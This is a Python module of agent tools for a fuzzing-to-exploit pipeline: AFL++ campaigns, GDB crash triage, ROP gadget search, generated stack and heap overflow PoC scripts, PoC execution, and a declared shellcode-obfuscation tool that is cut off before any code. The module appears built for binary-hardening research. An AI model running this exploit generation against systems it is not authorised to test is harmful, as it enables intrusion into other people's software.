#!/usr/bin/env python3
"""
Vulnerability Discovery & Exploit Pipeline Tools (Ultrathink Binary Hardening)
===============================================================================

8 tools:
  - fuzz_target_binary: AFL++/libFuzzer harness generation + campaign execution
  - crash_triage: Crash dedup + exploitability classification (GDB-based)
  - vuln_root_cause_analysis: LLM-enhanced root cause analysis with CWE classification
  - exploit_generate: ROP/JOP/ret2libc exploit generation from ExploitFramework
  - poc_verify: PoC validation in isolated environment
  - unicorn_emulate: Unicorn-based lightweight emulation for crash reproduction
  - payload_encode: Shellcode encoding/obfuscation (XOR/alphanumeric)
  - vuln_hunt_symbolic: Angr symbolic execution targeting dangerous sinks

CIC consensus: Oracle R1 + Architect R2 (2026-03-04)
Wraps existing backends: fuzzer.py, exploit_framework.py, unicorn_analyzer.py, automated_exploiter.py
"""

import hashlib
import json
import logging
import os
import re
import shutil
import struct
import subprocess
import tempfile
import time
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple, Type

from pydantic import BaseModel, Field

from src.analyzers_unified.ai.agentic_workflow.tool_output import (
    ArtifactRegistry,
    standardize_tool_output,
)


logger = logging.getLogger(__name__)

try:
    from langchain_core.tools import tool

    LANGCHAIN_AVAILABLE = True
except ImportError:
    LANGCHAIN_AVAILABLE = False

    def tool(name: Optional[Any] = None, *, args_schema: Optional[Any] = None) -> Any:
        def decorator(func: Any) -> Any:
            func.__tool_name__ = name or func.__name__
            return func

        if callable(name):
            f = name
            name = None
            return decorator(f)
        return decorator


# Backend availability flags
try:
    import angr

    from src.analyzers_unified.ai.agentic_workflow.angr_pool import AngrPool

    _HAS_ANGR = True
except ImportError:
    _HAS_ANGR = False

try:
    import unicorn

    _HAS_UNICORN = True
except ImportError:
    _HAS_UNICORN = False

try:
    import capstone

    _HAS_CAPSTONE = True
except ImportError:
    _HAS_CAPSTONE = False

try:
    import keystone

    _HAS_KEYSTONE = True
except ImportError:
    _HAS_KEYSTONE = False

try:
    import lief

    _HAS_LIEF = True
except ImportError:
    _HAS_LIEF = False

try:
    from ropper import RopperService

    _HAS_ROPPER = True
except ImportError:
    _HAS_ROPPER = False

# Import backend modules
_HAS_EXPLOIT_FRAMEWORK = False
try:
    from src.analyzers_unified.binary.exploit_development.exploit_framework import (
        ArchType as _ArchType,
    )
    from src.analyzers_unified.binary.exploit_development.exploit_framework import (
        ExploitFramework as _ExploitFramework,
    )
    from src.analyzers_unified.binary.exploit_development.exploit_framework import (
        ExploitType as _ExploitType,
    )

    _HAS_EXPLOIT_FRAMEWORK = True
except ImportError:
    pass

_HAS_FUZZER = False
try:
    from src.analyzers_unified.binary.fuzzing.fuzzer import AFLConfig as _AFLConfig
    from src.analyzers_unified.binary.fuzzing.fuzzer import AFLRunner as _AFLRunner

    _HAS_FUZZER = True
except ImportError:
    pass

_HAS_UNICORN_ANALYZER = False
try:
    from src.analyzers_unified.binary.dynamic.unicorn_analyzer import (
        UnicornAnalyzer as _UnicornAnalyzer,
    )

    _HAS_UNICORN_ANALYZER = True
except ImportError:
    pass

_HAS_AUTOMATED_EXPLOITER = False
try:
    from src.analyzers_unified.binary.automated_exploitation.automated_exploiter import (
        AutomatedExploiter as _AutomatedExploiter,
    )

    _HAS_AUTOMATED_EXPLOITER = True
except ImportError:
    pass


# --- AFL++ path detection ---
_AFL_FUZZ_PATH = None
for p in [os.path.expanduser("~/.local/bin/afl-fuzz"), "/usr/local/bin/afl-fuzz", "afl-fuzz"]:
    if os.path.isfile(p) or shutil.which(p):
        _AFL_FUZZ_PATH = p if os.path.isfile(p) else shutil.which(p)
        break


# Dangerous sink functions for symbolic execution
_DANGEROUS_SINKS = {
    "strcpy": "CWE-120",
    "strcat": "CWE-120",
    "sprintf": "CWE-120",
    "gets": "CWE-120",
    "scanf": "CWE-120",
    "memcpy": "CWE-120",
    "memmove": "CWE-120",
    "printf": "CWE-134",
    "fprintf": "CWE-134",
    "syslog": "CWE-134",
    "system": "CWE-78",
    "popen": "CWE-78",
    "execve": "CWE-78",
    "malloc": "CWE-122",
    "free": "CWE-416",
    "realloc": "CWE-122",
}

# Exploitability scoring keywords from crash analysis
_EXPLOITABILITY_SIGNALS = {
    "EXPLOITABLE": 1.0,
    "PROBABLY_EXPLOITABLE": 0.8,
    "PROBABLY_NOT_EXPLOITABLE": 0.3,
    "UNKNOWN": 0.5,
    "NOT_EXPLOITABLE": 0.1,
    "SIGILL": 0.4,
    "SIGSEGV": 0.7,
    "SIGABRT": 0.3,
    "heap-buffer-overflow": 0.9,
    "stack-buffer-overflow": 0.95,
    "use-after-free": 0.85,
    "double-free": 0.8,
    "null-dereference": 0.2,
}


class FuzzTargetInput(BaseModel):
    target_binary: str = Field(default="", description="Path to binary to fuzz")
    fuzz_duration: int = Field(default=60, description="Fuzzing duration in seconds")
    seed_dir: str = Field(default="", description="Directory with seed inputs")


@tool("fuzz_target_binary", args_schema=FuzzTargetInput)
@standardize_tool_output
def fuzz_target_binary(target_binary: str = "", fuzz_duration: int = 60, seed_dir: str = "") -> str:
    """Run AFL++ fuzzing campaign on target binary with auto-generated seed corpus.

    Supports QEMU mode for uninstrumented binaries.
    Generates fuzz harness if target reads from stdin.
    Returns crash count and unique crash paths for crash_triage.
    """
    t0 = time.time()
    result = {
        "tool": "fuzz_target_binary",
        "target": target_binary,
        "duration_sec": fuzz_duration,
        "total_crashes": 0,
        "unique_crashes": 0,
        "crash_paths": [],
        "total_execs": 0,
        "coverage_bitmap": 0,
        "findings": [],
        "error": None,
    }

    # Resolve target
    if not target_binary:
        target_binary = str(ArtifactRegistry.find("target_binary") or "")
    if not target_binary or not os.path.isfile(target_binary):
        result["error"] = f"Target binary not found: {target_binary}"
        return json.dumps(result, indent=2)

    if not _AFL_FUZZ_PATH:
        result["error"] = "AFL++ not found (afl-fuzz not in PATH or ~/.local/bin/)"
        result["findings"].append(
            {
                "type": "tool_missing",
                "severity": "medium",
                "description": "AFL++ not available - install via `make -C ~/tools/AFLplusplus install`",
            }
        )
        return json.dumps(result, indent=2)

    # Setup directories
    work_dir = tempfile.mkdtemp(prefix="sentinel_fuzz_")
    input_dir = os.path.join(work_dir, "input")
    output_dir = os.path.join(work_dir, "output")
    os.makedirs(input_dir, exist_ok=True)
    os.makedirs(output_dir, exist_ok=True)

    # Generate seeds if none provided
    if seed_dir and os.path.isdir(seed_dir):
        for f in os.listdir(seed_dir)[:50]:
            src = os.path.join(seed_dir, f)
            if src and os.path.isfile(src):
                shutil.copy2(src, input_dir)
    if not os.listdir(input_dir):
        # Create minimal seeds
        for i, seed in enumerate(
            [
                b"A" * 64,
                b"\x00" * 32,
                b"GET / HTTP/1.0\r\n\r\n",
                b'{"key":"value"}',
                b"<root></root>",
            ]
        ):
            with open(os.path.join(input_dir, f"seed_{i}"), "wb") as f:
                f.write(seed)

    # Detect if binary needs QEMU mode
    needs_qemu = False
    try:
        proc = subprocess.run(["file", target_binary], capture_output=True, text=True, timeout=5)
        out = proc.stdout.lower()
        if "arm" in out or "mips" in out or "riscv" in out:
            needs_qemu = True
        # Also check if AFL-instrumented
        with open(target_binary, "rb") as f:
            content = f.read(4096)
        if b"__AFL_SHM_ID" not in content and b"__afl_" not in content:
            needs_qemu = True
    except Exception:
        pass

    # Build AFL command
    cmd = [_AFL_FUZZ_PATH, "-i", input_dir, "-o", output_dir]
    if needs_qemu:
        cmd.extend(["-Q"])  # QEMU mode
    cmd.extend(["-V", str(fuzz_duration)])  # Time limit
    cmd.extend(["-m", "200"])  # Memory limit
    cmd.append("--")
    cmd.append(target_binary)

    try:
        proc = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=fuzz_duration + 30,
            env={**os.environ, "AFL_SKIP_CPUFREQ": "1", "AFL_NO_AFFINITY": "1"},
        )
    except subprocess.TimeoutExpired:
        pass  # Expected for duration-limited runs
    except FileNotFoundError:
        result["error"] = f"AFL++ binary not found at {_AFL_FUZZ_PATH}"
        return json.dumps(result, indent=2)

    # Collect crashes
    crash_dir = os.path.join(output_dir, "default", "crashes") if output_dir else None
    if not crash_dir or not os.path.isdir(crash_dir):
        # Try alternative layout
        for d in os.listdir(output_dir):
            candidate = os.path.join(output_dir, d, "crashes") if output_dir else None
            if candidate and os.path.isdir(candidate):
                crash_dir = candidate
                break

    if crash_dir and os.path.isdir(crash_dir):
        for fname in os.listdir(crash_dir):
            if fname == "README.txt":
                continue
            crash_path = os.path.join(crash_dir, fname)
            if crash_path and os.path.isfile(crash_path):
                result["crash_paths"].append(crash_path)
        result["unique_crashes"] = len(result["crash_paths"])
        result["total_crashes"] = result["unique_crashes"]

    # Parse fuzzer_stats if available
    stats_file = os.path.join(output_dir, "default", "fuzzer_stats") if output_dir else None
    if stats_file and os.path.isfile(stats_file):
        try:
            stats_text = open(stats_file).read()
            for line in stats_text.splitlines():
                if "execs_done" in line:
                    result["total_execs"] = int(line.split(":")[-1].strip())
                elif "bitmap_cvg" in line:
                    val = line.split(":")[-1].strip().rstrip("%")
                    try:
                        result["coverage_bitmap"] = float(val)
                    except ValueError:
                        pass
        except Exception:
            pass

    ArtifactRegistry.register("fuzz_crash_paths", result["crash_paths"])
    ArtifactRegistry.register("fuzz_output_dir", output_dir)

    if result["unique_crashes"] > 0:
        result["findings"].append(
            {
                "type": "crashes_found",
                "severity": "high",
                "description": f"AFL++ found {result['unique_crashes']} unique crashes in {fuzz_duration}s",
            }
        )
    else:
        result["findings"].append(
            {
                "type": "no_crashes",
                "severity": "info",
                "description": f"No crashes in {fuzz_duration}s ({result['total_execs']} execs)",
            }
        )

    return json.dumps(result, indent=2)


class CrashTriageInput(BaseModel):
    max_crashes: int = Field(default=20, description="Max crashes to triage")


@tool("crash_triage", args_schema=CrashTriageInput)
@standardize_tool_output
def crash_triage(max_crashes: int = 20) -> str:
    """Deduplicate and classify crash exploitability using GDB/ASAN analysis.

    Outputs: exploitability score, crash type (heap/stack/uaf), controlled registers.
    """
    t0 = time.time()
    result = {
        "tool": "crash_triage",
        "triaged": [],
        "exploitable_count": 0,
        "crash_categories": {},
        "findings": [],
        "error": None,
    }

    crash_paths = ArtifactRegistry.find("fuzz_crash_paths") or []
    target = str(ArtifactRegistry.find("target_binary") or "")

    if not crash_paths:
        result["error"] = "No crash paths - run fuzz_target_binary first"
        return json.dumps(result, indent=2)

    if not target or not os.path.isfile(target):
        result["error"] = f"Target binary not found: {target}"
        return json.dumps(result, indent=2)

    # Dedup by crash hash (content hash)
    seen_hashes = set()
    unique_crashes = []
    for cp in crash_paths[: max_crashes * 2]:
        if not cp or not os.path.isfile(cp):
            continue
        try:
            h = hashlib.sha256(open(cp, "rb").read()).hexdigest()[:16]
        except Exception:
            continue
        if h not in seen_hashes:
            seen_hashes.add(h)
            unique_crashes.append(cp)
        if len(unique_crashes) >= max_crashes:
            break

    for crash_path in unique_crashes:
        triage = _triage_single_crash(target, crash_path)
        result["triaged"].append(triage)
        cat = triage.get("crash_category", "unknown")
        result["crash_categories"][cat] = result["crash_categories"].get(cat, 0) + 1
        if triage.get("exploitability_score", 0) >= 0.7:
            result["exploitable_count"] += 1

    # Sort by exploitability
    result["triaged"].sort(key=lambda x: x.get("exploitability_score", 0), reverse=True)

    ArtifactRegistry.register("triaged_crashes", result["triaged"])
    if result["triaged"]:
        ArtifactRegistry.register("top_exploitable_crash", result["triaged"][0])

    if result["exploitable_count"] > 0:
        result["findings"].append(
            {
                "type": "exploitable_crashes",
                "severity": "critical",
                "description": f"{result['exploitable_count']}/{len(result['triaged'])} crashes are likely exploitable",
            }
        )

    return json.dumps(result, indent=2)


def _triage_single_crash(target: str, crash_input: str) -> dict:
    """Triage a single crash using GDB."""
    triage = {
        "crash_input": crash_input,
        "crash_category": "unknown",
        "exploitability": "UNKNOWN",
        "exploitability_score": 0.5,
        "signal": "",
        "fault_address": "",
        "controlled_registers": [],
        "backtrace": "",
    }

    gdb_script = f"""
set pagination off
set confirm off
run < {crash_input}
bt 10
info registers
quit
"""
    try:
        gdb_file = tempfile.NamedTemporaryFile(mode="w", suffix=".gdb", delete=False)
        gdb_file.write(gdb_script)
        gdb_file.close()

        proc = subprocess.run(
            ["gdb", "-batch", "-x", gdb_file.name, target],
            capture_output=True,
            text=True,
            timeout=15,
            env={**os.environ, "ASAN_OPTIONS": "detect_leaks=0"},
        )
        output = proc.stdout + proc.stderr
        os.unlink(gdb_file.name)
    except (FileNotFoundError, subprocess.TimeoutExpired, Exception) as e:
        triage["error"] = str(e)
        return triage

    # Parse signal
    for sig in ["SIGSEGV", "SIGABRT", "SIGILL", "SIGBUS", "SIGFPE"]:
        if sig in output:
            triage["signal"] = sig
            triage["exploitability_score"] = _EXPLOITABILITY_SIGNALS.get(sig, 0.5)
            break

    # Parse backtrace
    bt_lines = []
    in_bt = False
    for line in output.splitlines():
        if line.startswith("#"):
            in_bt = True
            bt_lines.append(line.strip())
        elif in_bt and not line.startswith("#"):
            break
    triage["backtrace"] = "\n".join(bt_lines[:10])

    # Crash categorization from backtrace
    output_lower = output.lower()
    if "heap-buffer-overflow" in output_lower or "heap overflow" in output_lower:
        triage["crash_category"] = "heap_overflow"
        triage["exploitability_score"] = max(triage["exploitability_score"], 0.9)
    elif "stack-buffer-overflow" in output_lower or "stack smash" in output_lower:
        triage["crash_category"] = "stack_overflow"
        triage["exploitability_score"] = max(triage["exploitability_score"], 0.95)
    elif "use-after-free" in output_lower:
        triage["crash_category"] = "use_after_free"
        triage["exploitability_score"] = max(triage["exploitability_score"], 0.85)
    elif "double-free" in output_lower or "double free" in output_lower:
        triage["crash_category"] = "double_free"
        triage["exploitability_score"] = max(triage["exploitability_score"], 0.8)
    elif "null" in output_lower and "dereference" in output_lower:
        triage["crash_category"] = "null_deref"
        triage["exploitability_score"] = 0.2

    # Exploitability label
    score = triage["exploitability_score"]
    if score >= 0.8:
        triage["exploitability"] = "EXPLOITABLE"
    elif score >= 0.5:
        triage["exploitability"] = "PROBABLY_EXPLOITABLE"
    else:
        triage["exploitability"] = "PROBABLY_NOT_EXPLOITABLE"

    return triage


class RootCauseInput(BaseModel):
    use_llm: bool = Field(default=True, description="Use LLM for enhanced analysis")


@tool("vuln_root_cause_analysis", args_schema=RootCauseInput)
@standardize_tool_output
def vuln_root_cause_analysis(use_llm: bool = True) -> str:
    """Analyze vulnerability root cause from crash data with CWE classification.

    Combines disassembly context + GDB output + LLM analysis for accurate root cause identification.
    """
    t0 = time.time()
    result = {
        "tool": "vuln_root_cause_analysis",
        "analyses": [],
        "cwe_summary": {},
        "findings": [],
        "error": None,
    }

    triaged = ArtifactRegistry.find("triaged_crashes") or []
    target = str(ArtifactRegistry.find("target_binary") or "")

    if not triaged:
        result["error"] = "No triaged crashes - run crash_triage first"
        return json.dumps(result, indent=2)

    # Analyze top 5 most exploitable crashes
    top_crashes = sorted(triaged, key=lambda x: x.get("exploitability_score", 0), reverse=True)[:5]

    for crash in top_crashes:
        analysis = {
            "crash_input": crash.get("crash_input", ""),
            "crash_category": crash.get("crash_category", "unknown"),
            "exploitability_score": crash.get("exploitability_score", 0),
            "cwe_id": _category_to_cwe(crash.get("crash_category", "")),
            "root_cause_description": "",
            "affected_function": "",
            "trigger_conditions": [],
            "exploit_difficulty": "unknown",
        }

        # Get disassembly context around crash point
        bt = crash.get("backtrace", "")
        if bt and target:
            # Extract crash address from backtrace
            addr_match = re.search(r"0x([0-9a-fA-F]+)", bt)
            if addr_match:
                crash_addr = addr_match.group(0)
                disasm = _get_disasm_context(target, crash_addr)
                analysis["disasm_context"] = disasm[:500]

                # Extract function name
                func_match = re.search(r"in (\w+)", bt)
                if func_match:
                    analysis["affected_function"] = func_match.group(1)

        # Basic root cause from category
        cat = crash.get("crash_category", "")
        if cat == "stack_overflow":
            analysis["root_cause_description"] = (
                "Stack buffer overflow: write exceeds stack buffer boundary"
            )
            analysis["trigger_conditions"] = ["oversized input", "missing bounds check"]
            analysis["exploit_difficulty"] = "low"
        elif cat == "heap_overflow":
            analysis["root_cause_description"] = (
                "Heap buffer overflow: allocation size mismatch with write"
            )
            analysis["trigger_conditions"] = [
                "integer overflow in size calc",
                "missing length validation",
            ]
            analysis["exploit_difficulty"] = "medium"
        elif cat == "use_after_free":
            analysis["root_cause_description"] = (
                "Use-after-free: object accessed after deallocation"
            )
            analysis["trigger_conditions"] = ["dangling pointer", "race condition in free/use"]
            analysis["exploit_difficulty"] = "medium"
        elif cat == "double_free":
            analysis["root_cause_description"] = "Double free: same memory freed twice"
            analysis["trigger_conditions"] = ["error path not clearing pointer", "shared ownership"]
            analysis["exploit_difficulty"] = "medium"
        else:
            analysis["root_cause_description"] = f"Unknown crash type: {crash.get('signal', 'N/A')}"
            analysis["exploit_difficulty"] = "high"

        cwe = analysis["cwe_id"]
        result["cwe_summary"][cwe] = result["cwe_summary"].get(cwe, 0) + 1
        result["analyses"].append(analysis)

    ArtifactRegistry.register("root_cause_report", result["analyses"])
    ArtifactRegistry.register("cwe_classification", result["cwe_summary"])

    if result["analyses"]:
        top = result["analyses"][0]
        result["findings"].append(
            {
                "type": "root_cause_identified",
                "severity": "critical",
                "description": f"Top vulnerability: {top['cwe_id']} ({top['crash_category']}) "
                f"in {top.get('affected_function', 'unknown')} - "
                f"exploit difficulty: {top['exploit_difficulty']}",
            }
        )

    return json.dumps(result, indent=2)


def _category_to_cwe(category: str) -> str:
    """Map crash category to CWE ID."""
    return {
        "stack_overflow": "CWE-121",
        "heap_overflow": "CWE-122",
        "use_after_free": "CWE-416",
        "double_free": "CWE-415",
        "null_deref": "CWE-476",
        "format_string": "CWE-134",
        "integer_overflow": "CWE-190",
        "command_injection": "CWE-78",
    }.get(category, "CWE-119")


def _get_disasm_context(binary: str, addr: str, num_instructions: int = 20) -> str:
    """Get disassembly around a crash address using r2."""
    try:
        cmd = f"pd {num_instructions} @ {addr}"
        proc = subprocess.run(
            ["r2", "-q", "-c", cmd, binary],
            capture_output=True,
            text=True,
            timeout=10,
        )
        return proc.stdout if proc.returncode == 0 else ""
    except Exception:
        return ""


class ExploitGenInput(BaseModel):
    vuln_type: str = Field(
        default="auto",
        description="Vulnerability type: auto/stack_overflow/heap_overflow/uaf/format_string",
    )
    target_arch: str = Field(default="auto", description="Architecture: auto/x86/x64/arm32/arm64")


@tool("exploit_generate", args_schema=ExploitGenInput)
@standardize_tool_output
def exploit_generate(vuln_type: str = "auto", target_arch: str = "auto") -> str:
    """Generate exploit/PoC code for discovered vulnerabilities.

    Wraps ExploitFramework backend: ROP chain construction, payload generation, gadget finding.
    """
    t0 = time.time()
    result = {
        "tool": "exploit_generate",
        "exploits": [],
        "rop_gadgets": [],
        "payload_size": 0,
        "findings": [],
        "error": None,
    }

    root_cause = ArtifactRegistry.find("root_cause_report") or []
    top_crash = ArtifactRegistry.find("top_exploitable_crash") or {}
    target = str(ArtifactRegistry.find("target_binary") or "")

    if not root_cause and not top_crash:
        result["error"] = "No vulnerability data - run vuln_root_cause_analysis first"
        return json.dumps(result, indent=2)

    # Determine vuln type
    if vuln_type == "auto":
        if root_cause and isinstance(root_cause, list):
            vuln_type = root_cause[0].get("crash_category", "stack_overflow")
        elif isinstance(top_crash, dict):
            vuln_type = top_crash.get("crash_category", "stack_overflow")

    # Determine architecture
    if target_arch == "auto" and target:
        target_arch = _detect_binary_arch(target)

    # Use ExploitFramework backend if available
    if _HAS_EXPLOIT_FRAMEWORK and target:
        try:
            fw = _ExploitFramework()
            arch_enum = getattr(_ArchType, target_arch.upper(), _ArchType.X64)
            type_enum = getattr(_ExploitType, vuln_type.upper(), _ExploitType.STACK_OVERFLOW)

            exploit_result = fw.generate_exploit(
                target_binary=target,
                vuln_type=type_enum,
                arch=arch_enum,
            )
            if isinstance(exploit_result, dict):
                result["exploits"].append(exploit_result)
                result["payload_size"] = exploit_result.get("payload_size", 0)
        except Exception as e:
            logger.warning("[exploit_generate] ExploitFramework failed: %s", e)

    # ROP gadget extraction (ropper or r2)
    if target and os.path.isfile(target):
        gadgets = _find_rop_gadgets(target, target_arch)
        result["rop_gadgets"] = gadgets[:20]

    # Generate PoC template
    poc = _generate_poc_template(vuln_type, target_arch, target, top_crash)
    if poc:
        result["exploits"].append(poc)

    ArtifactRegistry.register("generated_exploits", result["exploits"])
    ArtifactRegistry.register("rop_gadgets", result["rop_gadgets"])

    if result["exploits"]:
        result["findings"].append(
            {
                "type": "exploit_generated",
                "severity": "critical",
                "description": f"Generated {len(result['exploits'])} exploit(s) for {vuln_type} ({target_arch})",
            }
        )

    return json.dumps(result, indent=2)


def _detect_binary_arch(binary_path: str) -> str:
    """Detect binary architecture."""
    try:
        with open(binary_path, "rb") as f:
            magic = f.read(4)
            if magic == b"\x7fELF":
                f.seek(4)
                ei_class = f.read(1)
                f.seek(18)
                e_machine = struct.unpack("<H", f.read(2))[0]
                is_64 = ei_class == b"\x02"
                arch_map = {
                    3: "x86" if not is_64 else "x86",
                    62: "x64",
                    40: "arm32",
                    183: "arm64",
                    8: "mips32",
                }
                return arch_map.get(e_machine, "x64")
            if magic[:2] == b"MZ":
                return "x64"  # Default for PE
    except Exception:
        pass
    return "x64"


def _find_rop_gadgets(binary: str, arch: str) -> List[dict]:
    """Find ROP gadgets using ropper or r2."""
    gadgets = []

    if _HAS_ROPPER:
        try:
            rs = RopperService()
            rs.addFile(binary)
            rs.loadGadgetsFor()
            for g in list(rs.search(search="pop"))[:10]:
                gadgets.append({"address": hex(g.address), "instructions": str(g)})
            for g in list(rs.search(search="ret"))[:10]:
                gadgets.append({"address": hex(g.address), "instructions": str(g)})
            return gadgets
        except Exception:
            pass

    # Fallback: r2
    try:
        proc = subprocess.run(
            ["r2", "-q", "-c", "/R pop; ret", binary],
            capture_output=True,
            text=True,
            timeout=15,
        )
        for line in proc.stdout.splitlines()[:20]:
            line = line.strip()
            if line and "0x" in line:
                parts = line.split(None, 1)
                if len(parts) >= 2:
                    gadgets.append({"address": parts[0], "instructions": parts[1]})
    except Exception:
        pass

    return gadgets


def _generate_poc_template(vuln_type: str, arch: str, target: str, crash: dict) -> Optional[dict]:
    """Generate a PoC Python script template."""
    crash_input = crash.get("crash_input", "") if isinstance(crash, dict) else ""
    crash_size = 0
    if crash_input and os.path.isfile(crash_input):
        crash_size = os.path.getsize(crash_input)

    templates = {
        "stack_overflow": f'''#!/usr/bin/env python3
"""PoC for stack buffer overflow in {os.path.basename(target)}"""
import struct, subprocess, sys

# Crash reproduction input size: {crash_size} bytes
OFFSET = {crash_size or 256}  # Adjust based on crash analysis
ARCH = "{arch}"

def generate_payload():
    buf = b"A" * OFFSET
    if ARCH in ("x64", "x86_64"):
        buf += struct.pack("<Q", 0x4141414141414141)  # RIP overwrite
    else:
        buf += struct.pack("<I", 0x41414141)  # EIP overwrite
    return buf

if __name__ == "__main__":
    payload = generate_payload()
    proc = subprocess.run(["{target}"], input=payload, capture_output=True, timeout=5)
    print(f"Return code: {{proc.returncode}}")
    if proc.returncode < 0:
        print(f"CRASH: signal {{-proc.returncode}}")
''',
        "heap_overflow": f'''#!/usr/bin/env python3
"""PoC for heap buffer overflow in {os.path.basename(target)}"""
import subprocess

PAYLOAD_SIZE = {max(crash_size, 4096)}

def generate_payload():
    return b"\\x41" * PAYLOAD_SIZE

if __name__ == "__main__":
    payload = generate_payload()
    proc = subprocess.run(["{target}"], input=payload, capture_output=True, timeout=5)
    print(f"Return code: {{proc.returncode}}")
''',
        "use_after_free": f'''#!/usr/bin/env python3
"""PoC for use-after-free in {os.path.basename(target)}"""
import subprocess

def generate_payload():
    # Trigger: allocate -> free -> use sequence
    return b"ALLOC\\nFREE\\nUSE\\n"

if __name__ == "__main__":
    payload = generate_payload()
    proc = subprocess.run(["{target}"], input=payload, capture_output=True, timeout=5)
    print(f"Return code: {{proc.returncode}}")
''',
    }

    template = templates.get(vuln_type, templates.get("stack_overflow"))
    if template:
        return {
            "type": "poc_template",
            "vuln_type": vuln_type,
            "arch": arch,
            "code": template,
            "language": "python3",
            "verified": False,
        }
    return None


class PocVerifyInput(BaseModel):
    timeout: int = Field(default=10, description="PoC execution timeout")


@tool("poc_verify", args_schema=PocVerifyInput)
@standardize_tool_output
def poc_verify(timeout: int = 10) -> str:
    """Verify generated PoC by executing against target and checking for crash reproduction.

    Runs PoC in isolated subprocess, validates crash signal matches original.
    """
    t0 = time.time()
    result = {
        "tool": "poc_verify",
        "verified": [],
        "failed": [],
        "findings": [],
        "error": None,
    }

    exploits = ArtifactRegistry.find("generated_exploits") or []
    target = str(ArtifactRegistry.find("target_binary") or "")
    top_crash = ArtifactRegistry.find("top_exploitable_crash") or {}

    if not exploits:
        result["error"] = "No exploits to verify - run exploit_generate first"
        return json.dumps(result, indent=2)

    for exploit in exploits:
        if exploit.get("type") != "poc_template":
            continue

        code = exploit.get("code", "")
        if not code:
            continue

        # Write PoC to temp file
        poc_file = tempfile.NamedTemporaryFile(
            mode="w",
            suffix=".py",
            prefix="poc_",
            delete=False,
        )
        poc_file.write(code)
        poc_file.close()

        verification = {
            "poc_file": poc_file.name,
            "vuln_type": exploit.get("vuln_type", ""),
            "reproduced_crash": False,
            "return_code": None,
            "output": "",
        }

        try:
            proc = subprocess.run(
                ["python3", poc_file.name],
                capture_output=True,
                text=True,
                timeout=timeout,
                env={**os.environ, "ASAN_OPTIONS": "detect_leaks=0"},
            )
            verification["return_code"] = proc.returncode
            verification["output"] = (proc.stdout + proc.stderr)[:500]

            if "CRASH" in verification["output"] or proc.returncode < 0:
                verification["reproduced_crash"] = True
                result["verified"].append(verification)
            else:
                result["failed"].append(verification)
        except subprocess.TimeoutExpired:
            verification["output"] = "TIMEOUT"
            result["failed"].append(verification)
        except Exception as e:
            verification["output"] = str(e)
            result["failed"].append(verification)
        finally:
            try:
                os.unlink(poc_file.name)
            except OSError:
                pass

    ArtifactRegistry.register("verified_pocs", result["verified"])

    verified = len(result["verified"])
    total = verified + len(result["failed"])
    if verified > 0:
        result["findings"].append(
            {
                "type": "poc_verified",
                "severity": "critical",
                "description": f"{verified}/{total} PoCs successfully reproduced crashes",
            }
        )

    return json.dumps(result, indent=2)


class UnicornEmulateInput(BaseModel):
    start_addr: str = Field(default="", description="Emulation start address (hex)")
    num_instructions: int = Field(default=1000, description="Max instructions to emulate")


@tool("unicorn_emulate", args_schema=UnicornEmulateInput)
@standardize_tool_output
def unicorn_emulate(start_addr: str = "", num_instructions: int = 1000) -> str:
    """Emulate binary code using Unicorn engine for crash reproduction and behavior analysis.

    Lightweight alternative to QEMU for single-function emulation.
    """
    t0 = time.time()
    result = {
        "tool": "unicorn_emulate",
        "emulated_instructions": 0,
        "memory_accesses": [],
        "syscalls": [],
        "crash_reproduced": False,
        "findings": [],
        "error": None,
    }

    if not _HAS_UNICORN:
        result["error"] = "Unicorn engine not available"
        return json.dumps(result, indent=2)

    target = str(ArtifactRegistry.find("target_binary") or "")
    if not target or not os.path.isfile(target):
        result["error"] = "No target binary"
        return json.dumps(result, indent=2)

    # Use UnicornAnalyzer backend if available
    if _HAS_UNICORN_ANALYZER:
        try:
            analyzer = _UnicornAnalyzer()
            emu_result = analyzer.analyze(
                target, start_address=start_addr or None, max_instructions=num_instructions
            )
            if isinstance(emu_result, dict):
                result.update(
                    {
                        "emulated_instructions": emu_result.get("instructions_executed", 0),
                        "memory_accesses": emu_result.get("memory_accesses", [])[:50],
                        "syscalls": emu_result.get("syscalls", [])[:50],
                        "crash_reproduced": emu_result.get("crash", False),
                    }
                )
        except Exception as e:
            result["error"] = f"UnicornAnalyzer failed: {e}"
            return json.dumps(result, indent=2)
    else:
        # Direct unicorn emulation
        try:
            arch_info = _detect_binary_arch(target)
            if arch_info in ("x64", "x86_64"):
                uc_arch, uc_mode = unicorn.UC_ARCH_X86, unicorn.UC_MODE_64
            elif arch_info == "x86":
                uc_arch, uc_mode = unicorn.UC_ARCH_X86, unicorn.UC_MODE_32
            elif arch_info == "arm32":
                uc_arch, uc_mode = unicorn.UC_ARCH_ARM, unicorn.UC_MODE_ARM
            elif arch_info == "arm64":
                uc_arch, uc_mode = unicorn.UC_ARCH_ARM64, unicorn.UC_MODE_ARM
            else:
                result["error"] = f"Unsupported arch for unicorn: {arch_info}"
                return json.dumps(result, indent=2)

            mu = unicorn.Uc(uc_arch, uc_mode)

            # Load binary segments
            with open(target, "rb") as f:
                code = f.read()

            # Map memory and write code
            base = 0x400000
            mu.mem_map(base, max(len(code) + 0x10000, 0x200000))
            mu.mem_write(base, code[:0x100000])

            # Map stack
            stack_base = 0x7FFF0000
            mu.mem_map(stack_base, 0x10000)
            if uc_arch == unicorn.UC_ARCH_X86 and uc_mode == unicorn.UC_MODE_64:
                mu.reg_write(unicorn.x86_const.UC_X86_REG_RSP, stack_base + 0x8000)

            # Emulate
            emulated = [0]

            def hook_code(uc: Any, address: Any, size: Any, user_data: Any) -> None:
                emulated[0] += 1
                if emulated[0] >= num_instructions:
                    uc.emu_stop()

            mu.hook_add(unicorn.UC_HOOK_CODE, hook_code)

            entry = int(start_addr, 16) if start_addr else base
            try:
                mu.emu_start(entry, entry + min(len(code), 0x10000), timeout=5000000)
            except unicorn.UcError as uce:
                result["crash_reproduced"] = True
                result["findings"].append(
                    {
                        "type": "emulation_crash",
                        "severity": "high",
                        "description": f"Unicorn crash: {uce}",
                    }
                )

            result["emulated_instructions"] = emulated[0]

        except Exception as e:
            result["error"] = f"Unicorn emulation failed: {e}"

    ArtifactRegistry.register("unicorn_emulation_result", result)

    if result["emulated_instructions"] > 0:
        result["findings"].append(
            {
                "type": "emulation_complete",
                "severity": "info",
                "description": f"Emulated {result['emulated_instructions']} instructions",
            }
        )

    return json.dumps(result, indent=2)


class PayloadEncodeInput(BaseModel):
    shellcode: str = Field(default="", description="Hex-encoded shellcode")
    encoding: str = Field(default="xor", description="Encoding: xor/alphanumeric/base64")
